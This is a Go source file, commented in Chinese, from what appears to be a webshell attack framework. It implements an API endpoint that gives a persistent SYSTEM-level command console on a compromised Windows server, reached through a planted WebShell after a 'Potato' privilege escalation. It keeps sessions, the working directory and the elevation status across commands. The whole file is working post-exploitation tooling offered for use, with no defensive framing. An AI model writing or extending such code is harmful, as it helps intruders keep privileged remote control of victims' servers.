// potato_console.go 是Potato 提权后的持续命令接口。
//
// 与 /api/potato/exec 的区别：
//   - exec 每次都会重新上传并拉起Potato 工具，适合尚未持久化的一次性 SYSTEM 命令；
//   - console 假定当前 WebShell 已经是 SYSTEM（典型场景：应用池已改为 LocalSystem），
//     直接复用终端会话执行命令，保留 cwd 与命令历史，不会重复运行Potato 工具。
//
// 会话由 engine.Terminal() 管理（闲置 30 分钟清理）；前端只用 session id 续接。

package api

import (
	"aspartame/internal/engine/potato"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"strings"
	"time"
)

type potatoConsoleRequest struct {
	Name    string `json:"name"`
	Session string `json:"session,omitempty"`
	Command string `json:"command,omitempty"`
}

type potatoConsoleResponse struct {
	Success  bool   `json:"success"`
	Session  string `json:"session,omitempty"`
	Cwd      string `json:"cwd,omitempty"`
	User     string `json:"user,omitempty"`
	Elevated bool   `json:"elevated"`
	Output   string `json:"output,omitempty"`
	Message  string `json:"message,omitempty"`
	Error    string `json:"error,omitempty"`
}

// handlePotatoConsole 处理 POST /api/potato/console。
// command 为空时只建立/恢复会话并返回身份与 cwd，用于前端打开控制台时初始化。
func (s *Server) handlePotatoConsole(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.terminalReady(w) {
		return
	}
	var req potatoConsoleRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if !s.ensureCardOS(r.Context(), card).IsWindows() {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "Potato 控制台仅支持 Windows 目标"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 2*time.Minute)
	defer cancel()

	mgr := s.engine.Terminal()
	sess, ok := mgr.Resume(strings.TrimSpace(req.Session), card)
	if !ok {
		sess = mgr.Create(ctx, card)
	}
	user := sess.User()
	elevated := potato.IsSystemUser(user)
	resp := potatoConsoleResponse{
		Success:  true,
		Session:  sess.ID,
		Cwd:      sess.Cwd(),
		User:     user,
		Elevated: elevated,
	}
	if !elevated {
		resp.Message = "当前 WebShell 身份不是 SYSTEM（" + strings.TrimSpace(user) + "）；请先成功提权并持久化，或使用单次高权限执行"
	}
	if cmd := strings.TrimSpace(req.Command); cmd != "" {
		out, cwd, err := sess.Exec(ctx, mgr, card, cmd)
		resp.Cwd = cwd
		resp.Output = out
		if err != nil {
			resp.Success = false
			resp.Error = err.Error()
		}
	}
	writeJSON(w, http.StatusOK, resp)
}
